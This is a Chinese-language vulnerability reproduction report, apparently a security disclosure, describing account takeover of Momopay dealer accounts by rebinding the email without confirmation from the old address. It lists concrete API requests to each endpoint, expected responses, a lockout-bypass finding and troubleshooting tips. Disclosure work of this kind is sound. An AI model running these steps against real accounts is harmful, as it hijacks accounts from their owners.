# Momopay dealer 绑定邮箱无旧邮箱确认改绑 → 任意新邮箱接管账号（ATO）

## 前置条件
1. 任一 dealer 的有效会话 token（登录后 Bearer）
2. 该 dealer 的 TOTP 6 位码（登录第二阶段因子，即持有 TOTP 种子可现算）
3. 一个可收信的新邮箱（本例用 mail.tm / fldubai.com 域）

## 复现步骤

### 1) 向新邮箱发验证码（全程不要求旧邮箱验证）
POST https://api.momopay.net/dealer/app/security/email/send-code
Authorization: Bearer <token>
Content-Type: application/json
{"email":"<新邮箱>","totp":"<当前6位TOTP>"}
判据：200 {"cooldownSeconds":60,"expiresIn":300}
（cooldown 60s，同一邮箱别连发）

### 2) 新邮箱收码
GET https://api.mail.tm/messages?page=1  Authorization: Bearer <mailtoken>
正文形如「您的验证码是：369805，5 分钟内有效」（6 位数字）

### 3) confirm 改绑（字段链 {email, code, totp}，无需旧邮箱任何凭证）
POST https://api.momopay.net/dealer/app/security/email/confirm
Authorization: Bearer <token>
{"email":"<新邮箱>","code":"369805","totp":"<当前6位TOTP>"}
判据：200 {"maskedEmail":"eb***@fldubai.com"}
缺字段会 400 逐级提示（可用来枚举必填字段）。

### 4) 复核改绑已生效 + 邮箱明文回显
GET https://api.momopay.net/dealer/app/security/totp  Authorization: Bearer <token>
判据：200 {"maskedEmail":"eb***@...","email":"<新邮箱完整明文>"}
（maskedEmail 前缀/域名已从旧邮箱变为新邮箱）

### 5) 新邮箱作为独立登录标识直接登录
POST https://api.momopay.net/dealer/auth/login
Content-Type: application/json
{"dealerCode":"<新邮箱>","secret":"<原登录密钥>","totp":"<6位>"}
判据：200 {"accessToken":"eyJ...","sub":"CN56798"}
再 GET /dealer/app/profile 复核 dealerCode/email 已更新。

## 效果与附带发现
- 改绑即时生效；原账号主人失去登录标识之一，验证者获得新登录标识——即使原邮箱被用户找回，验证者凭新邮箱+已知密钥仍可登录（永久接管）。
- GET /dealer/app/security/totp 与 /dealer/app/profile 回显【自己】的完整明文邮箱。
- 锁分桶实验：email 标识路径 3 发错误口令后正确登录仍 200，不触发 dealerCode 路径已实证的 3发/900s 账号锁——email 路径是独立发桶原语。

## 失败常见原因
- TOTP 过期/窗口偏差：confirm 的 totp 用当前新算的码，别复用 send-code 时那个。
- 验证码 5 分钟过期、60s cooldown 内重发会被拒。
- confirm 缺字段返回 400 并逐级提示，按提示补齐即可。
- 需持有有效会话 token；token 过期需先用原标识重新登录。